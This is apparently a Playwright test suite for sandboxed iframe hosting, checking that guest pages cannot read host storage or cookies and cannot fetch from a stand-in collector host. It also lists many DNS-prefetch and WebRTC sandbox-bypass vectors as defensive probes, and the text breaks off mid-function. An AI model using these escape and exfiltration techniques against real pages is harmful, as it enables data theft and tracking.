import { build } from 'esbuild';
import { chromium, webkit, type Frame } from 'playwright';
import { buildCooperativeNavigationRuntimeScript } from '@happier-dev/peer-mediation/browser/collector/build';
import type { BrowserFrameNavigationCommand, BrowserFrameNavigationState } from '../types';
import { existsSync } from 'node:fs';
import { createSocket } from 'node:dgram';
import { mkdir, mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { artifactHtmlBundleFromBodyV1, type ArtifactHtmlBundleV1 } from '@happier-dev/protocol/artifacts/artifactHtmlV1';
import { buildWebAppContentSecurityPolicy } from '@happier-dev/protocol/webAppCsp';
import type { buildArtifactHtmlDocumentV1 } from '@happier-dev/protocol/artifacts/artifactHtmlDocumentV1';
import { resolveChromiumExecutable } from '@/dev/testkit/render/measureWebLayout';
import { buildWorkspaceHistoryBrowser } from '@/dev/testkit/render/buildWorkspaceHistoryBrowser.mjs';
import { createWorkspaceBrowserServer } from '@/dev/testkit/render/workspaceBrowserServer';
import { appendBrowserDiagnostics, collectBrowserDiagnostics } from '../../../../../../../packages/tests/src/testkit/uiE2e/browserDiagnostics';

// Chromium's injected harness is outside the test process's ambient Window declarations.
type HarnessWindow = Window & { previewFrameHarness: {
    reports: BrowserFrameNavigationState[];
    loads: () => number;
    command: (kind: BrowserFrameNavigationCommand['kind']) => void;
}; hostedFrameHarness: {
    mountPreview: (url: string) => void;
    mountRuntimeResources: () => Promise<void>;
    runtimeResourceReadPaths: string[];
    runtimeResourceCounts: { documentBytes: number };
    expireRuntimeResourceLease: () => void;
    disconnectRuntimeResourceHost: () => void;
    mount: (body: string, network: 'none' | 'open', networkOrigins?: string[], generatedSdk?: boolean) => void;
    mountBundle: (bundle: ArtifactHtmlBundleV1, options?: Parameters<typeof buildArtifactHtmlDocumentV1>[1]) => void;
    mountQuestionPage: (body: string) => void;
    mountCaller: (body: string) => void;
    mountCallerWork: (body: string) => void;
    mountConnectCaller: (body: string) => void;
    updateCallerWork: (title: string) => void;
    openedWorkRows: unknown[];
    mountWidget: (source: ArtifactHtmlBundleV1, viewportHeight: number) => void;
    mountMcpApp: (html: string, connectDomains: readonly string[]) => void;
    mountMovable: (body: string) => void;
    arrangeMovable: (next: Readonly<{ shown?: boolean; last?: boolean }>) => void;
    showMcpApp: (visible: boolean) => void;
    appToolCalls: string[];
    setCallerTheme: (theme: 'light' | 'dark') => void;
    heights: number[];
    events: string[];
    activations: boolean[];
    rejections: string[];
    push: (message: unknown) => void;
} };

type GeneratedProbeWindow = Window & { generatedProbe: Record<string, unknown>; violations: string[] };
const deniedOrigin = 'https://collector.example.test';
const generatedOptions = { generatedArtifactNonce: 'browser-nonce' };
function file(mime: string, content: string) {
    return { mime, contentBase64: Buffer.from(content).toString('base64') };
}

function generatedProbeBundle(): ArtifactHtmlBundleV1 {
    const bundle = artifactHtmlBundleFromBodyV1(`<script type="importmap">{"imports":{"remoteMapped":"${deniedOrigin}/mapped.js"}}</script>
        <link rel="stylesheet" href="styles/main.css"><script type="module" src="main.js"></script>
        <script>globalThis.markupInline=true</script><script src="data:text/javascript,globalThis.markupData=true"></script>
        <script src="payload.json"></script><script src="payload.html"></script><script src="payload.css"></script><script src="payload.txt"></script>
        <svg><script src="child.js">globalThis.markupSvg=true</script></svg>
        <p id="handler" onclick="globalThis.markupHandler=true">Guest</p>`);
    bundle.files['main.js'] = file('text/javascript', `
        import {value} from './child.js';
        const dynamicPath = './dynamic.js';
        const dynamic = await import(dynamicPath);
        globalThis.violations = [];
        addEventListener('securitypolicyviolation', event => violations.push(event.blockedURI));
        const observed = { origin: globalThis.origin };
        for (const [key, read] of Object.entries({
            hostStorage: () => top.localStorage.getItem('host-secret'),
            hostCookies: () => top.document.cookie,
            ownStorage: () => localStorage,
            ownCookies: () => document.cookie,
            literalEval: () => eval('1'),
            newFunction: () => new Function('return 1')(),
        })) { try { read(); observed[key] = 'ALLOWED'; } catch (error) { observed[key] = error.name; } }
        document.getElementById('handler').click();
        // Accepted F1 contract: readable nonces and data modules permit runtime
        // code creation inside the opaque guest; this is stricter for plain server frames.
        const nonce = [...document.scripts].map(script => script.nonce).find(Boolean);
        const script = document.createElement('script');
        script.nonce = nonce;
        script.textContent = 'globalThis.runtimeInline=true';
        document.head.append(script);
        const runtimeModule = 'data:text/javascript,' + encodeURIComponent('export const value=7');
        observed.runtimeModule = (await import(runtimeModule)).value;
        observed.runtimeInline = globalThis.runtimeInline === true;
        observed.value = value + dynamic.value;
        observed.localRead = (await (await fetch('./data.json')).json()).value;
        observed.color = getComputedStyle(document.body).color;
        for (const key of ['markupInline','markupData','markupSvg','markupHandler','jsonInjected','htmlInjected','cssInjected','plainInjected']) {
            observed[key] = globalThis[key] === true;
        }
        observed.classicRemote = await new Promise(resolve => {
            const script = document.createElement('script'); script.nonce = nonce;
            script.onload = () => resolve('ALLOWED'); script.onerror = () => resolve('blocked');
            script.src = '${deniedOrigin}/classic.js'; document.head.append(script);
        });
        const remoteDynamicUrl = '${deniedOrigin}/dynamic.js';
        for (const [key, operation] of Object.entries({
            dynamicRemote: () => import(remoteDynamicUrl),
            staticRemote: () => import('./remote-static.js'),
            mappedRemote: () => import('remoteMapped'),
        })) { try { await operation(); observed[key] = 'ALLOWED'; } catch (error) { observed[key] = error.name; } }
        globalThis.generatedProbe = observed;
    `);
    bundle.files['child.js'] = file('text/javascript', 'export const value=42;');
    bundle.files['dynamic.js'] = file('text/javascript', 'export const value=42;');
    bundle.files['remote-static.js'] = file('text/javascript', `import '${deniedOrigin}/static.js'; export const value=1;`);
    bundle.files['data.json'] = file('application/json', '{"value":42}');
    bundle.files['styles/main.css'] = file('text/css', '@import "./nested.css";');
    bundle.files['styles/nested.css'] = file('text/css', 'body { color: rgb(123, 45, 67); }');
    for (const [path, mime, flag] of [
        ['payload.json', 'application/json', 'jsonInjected'], ['payload.html', 'text/html', 'htmlInjected'],
        ['payload.css', 'text/css', 'cssInjected'], ['payload.txt', 'text/plain', 'plainInjected'],
    ]) bundle.files[path] = file(mime, `globalThis.${flag}=true;`);
    return bundle;
}

async function buildCallerWorkGuest(): Promise<string> {
    const client = await build({
        bundle: true, write: false, format: 'iife', platform: 'browser', conditions: ['happier-source'], minify: true,
        stdin: {
            resolveDir: fileURLToPath(new URL('../../../../../', import.meta.url)),
            contents: `
                import { createPluginUiHostApiClient } from '@happier-dev/plugin-sdk/ui/client';
                const resource = { hostRead: 'session.work.get', input: {} };
                const row = document.querySelector('#work-row');
                const title = document.querySelector('#work-title');
                const result = document.querySelector('#open-result');
                async function initialize() {
                    const api = await createPluginUiHostApiClient();
                    const refresh = async () => {
                        const snapshot = await api.readResource(resource);
                        const item = JSON.parse(new TextDecoder().decode(snapshot.bytes)).rows[0];
                        title.textContent = item.title;
                        row.hidden = !item.openable;
                        row.onclick = async () => {
                            try {
                                await api.openResource({ kind: 'sessionWorkRow', key: item.key });
                                result.textContent = 'opened';
                            } catch (error) { result.textContent = error.code; }
                        };
                    };
                    await api.watchResource(resource, event => { if (event.kind === 'invalidated') void refresh(); });
                    await refresh();
                    row.click();
                    addEventListener('message', event => { if (event.data === 'try-work-open') row.click(); });
                }
                initialize().catch(error => { result.textContent = error.code ?? error.message; });
            `,
        },
    });
    return `<label>Draft <input></label>
        <section id="scroll-area" style="height: 80px; overflow: auto"><div style="height: 320px">Report details</div></section>
        <p id="work-title" role="status"></p><button id="work-row" hidden>Open Work row</button><output id="open-result"></output>
        <script>${client.outputFiles[0].text}</script>`;
}

function readWorkGuestPosition(guest: Frame) {
    return guest.evaluate(() => {
        const input = document.querySelector<HTMLInputElement>('input')!;
        return {
            focused: document.activeElement === input,
            draft: input.value,
            start: input.selectionStart,
            end: input.selectionEnd,
            scrollTop: document.querySelector('#scroll-area')!.scrollTop,
            timeOrigin: performance.timeOrigin,
        };
    });
}

let script = '';
let origin: string;
const server = createWorkspaceBrowserServer(() => script, async (request, response) => {
    if (new URL(request.url ?? '/', 'http://localhost').pathname === '/mcp-app-sandbox.html') {
        response.setHeader('Content-Type', 'text/html; charset=utf-8');
        response.setHeader('Content-Security-Policy', "frame-ancestors 'self'");
        response.end(await readFile(new URL('../../../../../public/mcp-app-sandbox.html', import.meta.url)));
        return true;
    }
    const policy = buildWebAppContentSecurityPolicy({ html: '', pathname: '/' });
    response.setHeader('Content-Security-Policy', policy.enforced);
    if (policy.reportOnly) response.setHeader('Content-Security-Policy-Report-Only', policy.reportOnly);
    return false;
});
beforeAll(async () => {
    script = await buildWorkspaceHistoryBrowser({
        entryFile: 'sources/components/browser/frame/engines/WebIframeEngine.browserHarness.tsx',
        // Package/Expo assets are an external boundary; caller HTML does not
        // need any installed plugin bytes. The real host and transport remain.
        boundaryFiles: {
            'sources/sync/domains/plugins/availability/generatedBundledPluginUiArtifacts.js': 'sources/dev/testkit/mocks/bundledPluginUiAssets.ts',
            'sources/text/localeAssets.generated.js': 'sources/dev/testkit/mocks/emptyLocaleAssets.ts',
            'sources/text/localeAssets.generated.web.js': 'sources/dev/testkit/mocks/emptyLocaleAssets.ts',
        },
        boundaryModules: {
            'node:async_hooks': 'sources/dev/testkit/render/workflowRouteStartupNodeBoundary.ts',
        },
        lazy: false,
    });
    await new Promise<void>(resolve => server.listen(0, '127.0.0.1', resolve));
    const address = server.address();
    if (!address || typeof address === 'string') throw new Error('Frame browser boundary did not bind');
    origin = `http://127.0.0.1:${address.port}`;
}, 1_200_000);
afterAll(async () => {
    if (server.listening) await new Promise<void>((resolve, reject) => server.close(error => error ? reject(error) : resolve()));
    script = '';
});

it('returns from an outside page to the last cooperative preview document', async () => {
    const browser = await chromium.launch({ executablePath: resolveChromiumExecutable(), headless: true, args: ['--no-sandbox'] });
    try {
        const page = await browser.newPage();
        const preview = 'https://preview.example.test';
        const outside = 'https://outside.example.test';
        const documentB = `${preview}/b?tab=2#section`;
        const reporter = buildCooperativeNavigationRuntimeScript('null');
        await page.route(`${preview}/**`, async route => {
            const url = new URL(route.request().url());
            if (url.searchParams.has('__happierCollectorState')) {
                await route.fulfill({ json: { state: 'available' },
                    headers: { 'Access-Control-Allow-Origin': origin, 'Access-Control-Allow-Credentials': 'true' } });
                return;
            }
            await route.fulfill({ contentType: 'text/html', body: url.pathname === '/a'
                ? `<title>Page A</title><a href="${documentB}">Page B</a><script>${reporter}</script>`
                : `<title>Page B</title><h1>Page B</h1><a href="${outside}/">Leave preview</a><script>${reporter}</script>` });
        });
        await page.route(`${outside}/**`, route => route.fulfill({ contentType: 'text/html', body: '<h1>Outside page</h1>' }));
        await page.goto(origin);
        await page.addScriptTag({ url: `${origin}/bundle.js` });
        await page.evaluate(url => (window as unknown as HarnessWindow).hostedFrameHarness.mountPreview(url), `${preview}/a`);
        const frame = page.frameLocator('[data-testid="preview"]');
        const readReports = () => page.evaluate(() => (window as unknown as HarnessWindow).previewFrameHarness.reports);
        const loadCount = () => page.evaluate(() => (window as unknown as HarnessWindow).previewFrameHarness.loads());
        const command = (kind: BrowserFrameNavigationCommand['kind']) =>
            page.evaluate(value => (window as unknown as HarnessWindow).previewFrameHarness.command(value), kind);
        await expect.poll(async () => (await readReports()).at(-1)).toMatchObject({ url: `${preview}/a`, loading: false, canGoBack: false });
        expect((await readReports()).every(report => report.url === `${preview}/a`)).toBe(true);
        await frame.getByRole('link', { name: 'Page B' }).click();
        await expect.poll(async () => (await readReports()).at(-1)).toMatchObject({ url: documentB, loading: false, canGoBack: true });
        await command('goBack');
        await expect.poll(async () => (await readReports()).at(-1)).toMatchObject({ url: `${preview}/a`, loading: false, canGoForward: true });
        await command('goForward');
        await expect.poll(async () => (await readReports()).at(-1)).toMatchObject({ url: documentB, loading: false, canGoBack: true });

        const beforeOutside = await loadCount();
        await frame.getByRole('link', { name: 'Leave preview' }).click();
        await frame.getByRole('heading', { name: 'Outside page' }).waitFor();
        await expect.poll(loadCount).toBeGreaterThan(beforeOutside);
        const outsideReport = (await readReports()).at(-1);
        await command('goBack');
        await frame.getByRole('heading', { name: 'Page B' }).waitFor({ timeout: 5_000 });
        expect(outsideReport).toMatchObject({ loading: false, canGoBack: true, canGoForward: false });
        expect(outsideReport?.url).toBeUndefined();
        const reports = await readReports();
        expect(reports.every(report => !report.url || new URL(report.url).origin === preview)).toBe(true);

        await command('reload');
        await expect.poll(async () => (await readReports()).at(-1)).toMatchObject({ url: documentB, loading: false, navigationGeneration: 2 });
        await frame.getByRole('heading', { name: 'Page B' }).waitFor();
    } finally {
        await browser.close();
    }
}, 60_000);

it('reads verified hosted resources on demand over the opaque document port', async () => {
    const browser = await chromium.launch({ executablePath: resolveChromiumExecutable(), headless: true, args: ['--no-sandbox'] });
    try {
        const page = await browser.newPage();
        const diagnostics = collectBrowserDiagnostics({ page });
        try {
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.mountRuntimeResources());
            const readPaths = () => page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.runtimeResourceReadPaths);
            expect((await readPaths()).sort()).toEqual(['app.js', 'index.html', 'preloaded.worker-TEST.js']);
            const documentBytes = await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.runtimeResourceCounts.documentBytes);
            expect(documentBytes).toBeGreaterThan(0);
            expect(documentBytes).toBeLessThan(25_907_162);

            const frame = page.frameLocator('[data-testid="guest"]').frameLocator('iframe');
            const started = frame.locator('#ready');
            await expect.poll(() => started.textContent(), { timeout: 15_000 }).toBe('Started');
            expect(await started.evaluate(() => self.origin)).toBe('null');

            const invoke = async (name: string, selector: string, expected: string) => {
                await started.evaluate((_element, callback) => { void Reflect.get(globalThis, callback)(); }, name);
                await expect.poll(() => frame.locator(selector).textContent()).toBe(expected);
            };
            await invoke('readPage', '#page', 'true');
            await invoke('readWorker', '#worker', 'true');
            await started.evaluate(() => {
                document.querySelector('#worker')!.textContent = '';
                Reflect.get(globalThis, 'readWorker')(true);
            });
            await expect.poll(() => frame.locator('#worker').textContent()).toBe('true');
            await invoke('readUnknown', '#unknown', 'TypeError');
            expect((await readPaths()).sort()).toEqual([
                'app.js', 'engine.worker-TEST.js', 'index.html', 'large.wasm', 'large.wasm', 'large.wasm', 'preloaded.worker-TEST.js',
            ]);

            await invoke('abortResourceRequest', '#expired', 'InvalidStateError,abort');
            await started.evaluate(() => { void Reflect.get(globalThis, 'readPending')(); });
            await expect.poll(async () => (await readPaths()).filter(path => path === 'pending.wasm')).toHaveLength(2);
            await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.disconnectRuntimeResourceHost());
            await expect.poll(() => frame.locator('#expired').textContent()).toBe('artifact_lease_revoked');
            await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.expireRuntimeResourceLease());
        } catch (error) {
            throw appendBrowserDiagnostics(error, diagnostics());
        }
    } finally {
        await browser.close();
    }
}, 60_000);

describe('caller-authored hosted frame requests in Chromium', () => {
    it('lets trusted plugin pages create local nested frames while caller HTML retains its refusal', async () => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable(), headless: true, args: ['--no-sandbox'] });
        try {
            const page = await browser.newPage();
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            const bundle = artifactHtmlBundleFromBodyV1(`<iframe srcdoc="<p>Static child</p>"></iframe><script>
                globalThis.generatedProbe = {};
                try {
                    const child = document.createElement('iframe');
                    child.srcdoc = '<p>Dynamic child</p>';
                    document.body.append(child);
                    generatedProbe.dynamic = 'created';
                } catch (error) { generatedProbe.dynamic = error.name; }
                generatedProbe.children = document.querySelectorAll('iframe').length;
                try { top.document.body; generatedProbe.host = 'read'; }
                catch (error) { generatedProbe.host = error.name; }
            </script>`);
            for (const pluginAuthored of [false, true]) {
                await page.evaluate(({ bundle, pluginAuthored }) => (
                    (window as unknown as HarnessWindow).hostedFrameHarness.mountBundle(bundle, { pluginAuthored })
                ), { bundle, pluginAuthored });
                await page.waitForFunction(() => (window as unknown as HarnessWindow).hostedFrameHarness.events.includes('load'));
                const frame = page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame())!;
                await frame.waitForFunction(() => (window as unknown as GeneratedProbeWindow).generatedProbe !== undefined);
                expect(await frame.evaluate(() => (window as unknown as GeneratedProbeWindow).generatedProbe)).toEqual({
                    dynamic: pluginAuthored ? 'created' : 'SecurityError', children: pluginAuthored ? 2 : 0, host: 'SecurityError',
                });
                if (pluginAuthored) {
                    await expect.poll(async () => frame.childFrames().length).toBe(2);
                    expect(await Promise.all(frame.childFrames().map(child => child.locator('p').innerText())))
                        .toEqual(['Static child', 'Dynamic child']);
                }
            }
        } finally { await browser.close(); }
    });

    it('shows an MCP App that answers, keeps it out of the App, and starts it again when its screen returns', async () => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable(), headless: true, args: ['--no-sandbox'] });
        try {
            const page = await browser.newPage();
            const outside: string[] = [];
            await page.route('https://**/*', route => { outside.push(route.request().url()); return route.fulfill({ body: 'reached' }); });
            await page.goto(origin);
            await page.evaluate(() => { localStorage.setItem('host-secret', 'private'); document.cookie = 'host-secret=private'; });
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            await page.evaluate(html => (window as unknown as HarnessWindow).hostedFrameHarness.mountMcpApp(html, []), `<p id="shown"></p><button>Save</button><script>
                let next = 0; const waiting = {};
                const call = (method, params) => new Promise(resolve => { const id = ++next; waiting[id] = resolve; parent.postMessage({ jsonrpc: '2.0', id, method, params }, '*'); });
                const shown = document.getElementById('shown');
                addEventListener('message', ({ data }) => {
                    if (waiting[data.id]) waiting[data.id](data.result);
                    if (data.method === 'ui/notifications/tool-result') shown.textContent = data.params.content[0].text;
                });
                document.querySelector('button').onclick = async () => { shown.textContent = (await call('tools/call', { name: 'save', arguments: {} })).content[0].text; };
                call('ui/initialize', { protocolVersion: '2026-01-26', appInfo: { name: 'sales', version: '1' }, appCapabilities: {} })
                    .then(() => parent.postMessage({ jsonrpc: '2.0', method: 'ui/notifications/initialized' }, '*'));
            </script>`);
            const app = page.frameLocator('[data-testid="mcp-app-frame"]').frameLocator('iframe');
            await expect.poll(() => app.locator('#shown').textContent(), { timeout: 15_000 }).toBe('Sales 42');
            await app.locator('button').click();
            await expect.poll(() => app.locator('#shown').textContent()).toBe('save answered');
            expect(await page.locator('#fallback').count()).toBe(0);

            const sandboxPage = page.frames().find(frame => frame.parentFrame() === page.mainFrame())!;
            for (const frame of [sandboxPage, sandboxPage.childFrames()[0]!]) {
                expect(await frame.evaluate(async () => {
                    const read = (value: () => unknown) => { try { value(); return 'ALLOWED'; } catch { return 'blocked'; } };
                    return {
                        origin: globalThis.origin,
                        hostDom: read(() => top!.document.body),
                        hostStorage: read(() => top!.localStorage.getItem('host-secret')),
                        ownStorage: read(() => localStorage),
                        cookies: read(() => document.cookie),
                        navigateHost: read(() => { top!.location.href = 'https://collector.example.test/replaced'; }),
                        popup: window.open('https://collector.example.test/popup') === null ? 'blocked' : 'ALLOWED',
                    };
                })).toEqual({ origin: 'null', hostDom: 'blocked', hostStorage: 'blocked', ownStorage: 'blocked', cookies: 'blocked', navigateHost: 'blocked', popup: 'blocked' });
            }
            expect(await sandboxPage.childFrames()[0]!.evaluate(() => fetch('https://collector.example.test/data').then(() => 'ALLOWED', () => 'blocked'))).toBe('blocked');
            expect(new URL(page.url()).origin).toBe(origin);

            await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.showMcpApp(false));
            await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.showMcpApp(true));
            await expect.poll(() => app.locator('#shown').textContent(), { timeout: 15_000 }).toBe('Sales 42');
            await app.locator('button').click();
            await expect.poll(() => app.locator('#shown').textContent()).toBe('save answered');
            expect(await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.appToolCalls)).toEqual(['save', 'save']);
            expect(outside).toEqual([]);
        } finally { await browser.close(); }
    }, 60_000);
    it('lets trusted plugin pages use fullscreen while caller HTML stays refused', async () => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable(), headless: true, args: ['--no-sandbox'] });
        try {
            const page = await browser.newPage();
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            const bundle = artifactHtmlBundleFromBodyV1(`<button id="go">Fullscreen</button><script>
                globalThis.generatedProbe = { fullscreen: document.fullscreenEnabled };
                document.getElementById('go').addEventListener('click', () => document.documentElement.requestFullscreen()
                    .then(() => { generatedProbe.entered = document.fullscreenElement !== null; },
                        error => { generatedProbe.entered = error.name + ': ' + error.message; }));
            </script>`);
            for (const pluginAuthored of [false, true]) {
                await page.evaluate(({ bundle, pluginAuthored }) => (
                    (window as unknown as HarnessWindow).hostedFrameHarness.mountBundle(bundle, { pluginAuthored })
                ), { bundle, pluginAuthored });
                await page.waitForFunction(() => (window as unknown as HarnessWindow).hostedFrameHarness.events.includes('load'));
                const frame = page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame())!;
                await frame.waitForFunction(() => (window as unknown as GeneratedProbeWindow).generatedProbe !== undefined);
                expect(await frame.evaluate(() => (window as unknown as GeneratedProbeWindow).generatedProbe)).toEqual({ fullscreen: pluginAuthored });
                if (pluginAuthored) {
                    // A person's click inside the plugin page actually enters fullscreen.
                    await frame.click('#go');
                    await frame.waitForFunction(() => (window as unknown as GeneratedProbeWindow).generatedProbe.entered !== undefined);
                    expect(await frame.evaluate(() => (window as unknown as GeneratedProbeWindow).generatedProbe.entered)).toBe(true);
                }
            }
        } finally { await browser.close(); }
    });

    it('denies RTC ICE and DNS prefetch from generated and hosted documents', async () => {
        const stun = createSocket('udp4');
        let packets = 0;
        stun.on('message', (message, remote) => {
            if (message.length < 20 || message.readUInt32BE(4) !== 0x2112a442) return;
            packets++;
            // Real local STUN responder: complete gathering rather than waiting
            // for Chromium's network timeout. Only synthetic probe bytes arrive.
            const response = Buffer.alloc(32);
            response.writeUInt16BE(0x0101, 0);
            response.writeUInt16BE(12, 2);
            message.copy(response, 4, 4, 20);
            response.writeUInt16BE(0x0020, 20);
            response.writeUInt16BE(8, 22);
            response[25] = 1;
            response.writeUInt16BE(remote.port ^ 0x2112, 26);
            response.writeUInt32BE((0xcb007101 ^ 0x2112a442) >>> 0, 28);
            stun.send(response, remote.port, remote.address);
        });
        await new Promise<void>(resolve => stun.bind(0, '127.0.0.1', resolve));
        const stunAddress = stun.address();
        const scratch = await mkdtemp(path.join(tmpdir(), 'happier-frame-egress-'));
        const netLog = path.join(scratch, 'netlog.json');
        // Incognito/background-network suppression can disable DNS prediction
        // before document policy is involved. Use an empty regular profile and
        // network prediction enabled so the positive control reaches DNS.
        const profile = path.join(scratch, 'profile');
        await mkdir(path.join(profile, 'Default'), { recursive: true });
        await writeFile(path.join(profile, 'Default/Preferences'), JSON.stringify({ net: { network_prediction_options: 0 } }));
        const browser = await chromium.launchPersistentContext(path.join(scratch, 'profile'), {
            executablePath: resolveChromiumExecutable(),
            ignoreDefaultArgs: ['--disable-background-networking'],
            args: [`--log-net-log=${netLog}`],
        });
        const counts: number[] = [];
        let dnsCounts: number[] = [];
        try {
            const page = await browser.newPage();
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            // Structural vectors would rewrite the unguarded harness page, so the
            // control runs only link-hint vectors; guest denials are asserted below.
            const probe = (dnsHost: string, control = false) => `
                const optIn = document.createElement('meta'); optIn.httpEquiv = 'x-dns-prefetch-control';
                optIn.content = 'on'; document.head.append(optIn);
                const denied = {};
                for (const [name, mutate] of Object.entries({
                    property: link => { link.rel = 'dns-prefetch'; },
                    mixedCase: link => { link.rel = 'stylesheet\\tDNS-PREFETCH\\nicon'; },
                    attribute: link => link.setAttribute('rel', 'dns-prefetch'),
                    detachedPrototype: link => { const set = Element.prototype.setAttribute; Object.setPrototypeOf(link, null); set.call(link, 'rel', 'dns-prefetch'); },
                    namespace: link => link.setAttributeNS(null, 'rel', 'dns-prefetch'),
                    token: link => link.relList.add('dns-prefetch'),
                    toggle: link => link.relList.toggle('dns-prefetch'),
                    replace: link => { link.rel = 'icon'; link.relList.replace('icon', 'dns-prefetch'); },
                    tokenValue: link => { link.relList.value = 'dns-prefetch'; },
                    forwarded: link => { link.relList = 'dns-prefetch'; },
                    attributeNode: link => { const attr = document.createAttribute('rel'); attr.value = 'dns-prefetch'; link.setAttributeNode(attr); },
                    attributeMap: link => { const attr = document.createAttribute('rel'); attr.value = 'dns-prefetch'; link.attributes.setNamedItem(attr); },
                    attrValue: link => { link.setAttribute('rel', ''); link.getAttributeNode('rel').value = 'dns-prefetch'; },
                    nodeValue: link => { link.setAttribute('rel', ''); link.getAttributeNode('rel').nodeValue = 'dns-prefetch'; },
                    textContent: link => { link.setAttribute('rel', ''); link.getAttributeNode('rel').textContent = 'dns-prefetch'; },
                    html: link => { link.outerHTML = '<link rel="dns-prefetch" href="http://html.${dnsHost}/">'; },
                    parsed: link => { const parsed = new DOMParser().parseFromString('<link rel="dns-prefetch" href="http://parsed.${dnsHost}/">', 'text/html'); document.head.append(parsed.querySelector('link')); },
                    fragment: link => { const range = document.createRange(); range.selectNode(link); link.replaceWith(range.createContextualFragment('<link rel="dns-prefetch" href="http://fragment.${dnsHost}/">')); },
                    coercion: link => { let calls = 0; link.setAttribute({toString: () => ++calls === 1 ? 'class' : 'rel'}, 'dns-prefetch'); },
                    preconnect: link => { link.rel = 'preconnect'; },
                    ${control ? '' : `bodySetter: () => { document.body = new DOMParser().parseFromString('<body><p>Guest</p><link rel="dns-prefetch" href="http://body.${dnsHost}/"><iframe></iframe></body>', 'text/html').body; },
                    surroundContents: () => { const range = document.createRange(); range.selectNodeContents(document.body); range.surroundContents(new DOMParser().parseFromString('<iframe></iframe>', 'text/html').querySelector('iframe')); },
                    editingCommand: () => { const editor = document.createElement('div'); editor.contentEditable = 'true'; document.body.append(editor); editor.focus(); document.execCommand('insertHTML', false, '<link rel="dns-prefetch" href="http://edit.${dnsHost}/"><iframe></iframe>'); },
                    customizedBuiltIn: () => { customElements.define('probe-frame-' + Math.random().toString(36).slice(2), class extends HTMLIFrameElement {}, { extends: 'iframe' }); },
                    createIntrinsics: () => { const lower = String.prototype.toLowerCase; try { String.prototype.toLowerCase = () => 'div'; const frame = document.createElement('iframe'); const range = document.createRange(); range.selectNodeContents(document.body); range.surroundContents(frame); } finally { String.prototype.toLowerCase = lower; } },
                    xmlDocumentElement: () => { const frame = document.implementation.createDocument('http://www.w3.org/1999/xhtml', 'iframe').documentElement; const range = document.createRange(); range.selectNodeContents(document.body); range.surroundContents(frame); },
                    xhrDocument: () => new Promise((resolve, reject) => {
                        const request = new XMLHttpRequest(); request.open('GET', 'data:text/html,%3Ciframe%3E%3C/iframe%3E'); request.responseType = 'document';
                        request.onload = () => { try { resolve(request.response); } catch (error) { reject(error); } };
                        // A CSP-refused request never yields a document either.
                        request.onerror = () => reject(new DOMException('XHR refused', 'SecurityError')); request.send();
                    }),`}
                    intrinsics: link => {
                        const lower = String.prototype.toLowerCase, exec = RegExp.prototype.exec, min = Math.min;
                        try { String.prototype.toLowerCase = () => 'stylesheet'; RegExp.prototype.exec = () => null; Math.min = () => 0;
                            link.relList.add('dns-prefetch');
                        } finally { String.prototype.toLowerCase = lower; RegExp.prototype.exec = exec; Math.min = min; }
                    },
                })) {
                    const link = document.createElement('link'); link.href = 'http://' + name + '.${dnsHost}/'; document.head.append(link);
                    try { await mutate(link); denied[name] = false; } catch (error) { denied[name] = error.name === 'SecurityError'; }
                }
                try {
                    const peer = new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${stunAddress.port}'}]});
                    peer.createDataChannel('synthetic');
                    await peer.setLocalDescription(await peer.createOffer());
                    await new Promise(resolve => {
                        if (peer.iceGatheringState === 'complete') resolve();
                        else peer.onicegatheringstatechange = () => { if (peer.iceGatheringState === 'complete') resolve(); };
                    });
                    peer.close();
                    globalThis.generatedProbe = {rtc:'gathered', host:'${dnsHost}', denied};
                } catch (error) { globalThis.generatedProbe = {rtc:error.name, host:'${dnsHost}', denied}; }
                // Restore attempts would delete natives in the unguarded control page.
                restore: { if (${control}) break restore;
                generatedProbe.restore = ['RTCPeerConnection','webkitRTCPeerConnection','RTCDataChannel'].map(name => ({
                    name, available: typeof globalThis[name] === 'function',
                    configurable: Object.getOwnPropertyDescriptor(globalThis, name)?.configurable,
                    writable: Object.getOwnPropertyDescriptor(globalThis, name)?.writable,
                    deleted: Reflect.deleteProperty(globalThis, name),
                    redefined: Reflect.defineProperty(globalThis, name, {value: function restored(){}}),
                    assigned: Reflect.set(globalThis, name, function restored(){}),
                }));
                generatedProbe.dnsRestore = [
                    [HTMLLinkElement.prototype, 'rel'], [HTMLLinkElement.prototype, 'relList'],
                    [Element.prototype, 'setAttribute'], [Element.prototype, 'setAttributeNS'],
                    [DOMTokenList.prototype, 'add'], [DOMTokenList.prototype, 'value'],
                    [NamedNodeMap.prototype, 'setNamedItem'], [Attr.prototype, 'value'],
                ].map(([owner, name]) => ({ deleted: Reflect.deleteProperty(owner, name),
                    redefined: Reflect.defineProperty(owner, name, {configurable:true}) }));
                const ordinary = document.createElement('p'); ordinary.classList.add('dns-prefetch');
                generatedProbe.ordinary = ordinary.classList.contains('dns-prefetch')
                    && new DOMParser().parseFromString('<p>Parsed</p>', 'text/html').body.textContent === 'Parsed';
                generatedProbe.nestedFrames = document.querySelectorAll('iframe, frame, object, embed').length;
                }
            `;
            // Positive control outside the policy, through the same Chromium
            // and UDP collector. Request routing cannot observe ICE or DNS.
